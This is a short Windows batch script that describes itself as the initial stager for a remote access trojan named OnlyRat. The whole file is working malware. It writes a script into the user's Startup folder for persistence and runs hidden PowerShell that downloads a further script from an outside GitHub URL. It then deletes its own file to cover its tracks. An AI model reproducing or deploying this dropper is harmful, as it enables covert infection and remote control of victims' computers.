@echo off
@REM Initial stagger for OnlyRat
@REM Created by : COSMO
@REM move into startup directory
@REM Get the initial directory
set "INITIALPATH=%cd%"
cd C:/Users/%username%/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup
@REM write payloads to startup
(echo powershell powershell.exe -windowstyle hidden "Invoke-WebRequest -Uri https://github.com/dktemmy/RAT/blob/main/Resources/wget.ps1?raw=true")> wget.ps1
powershell ./wget.ps1
cd "%INITIALPATH%"
del initial.cmd
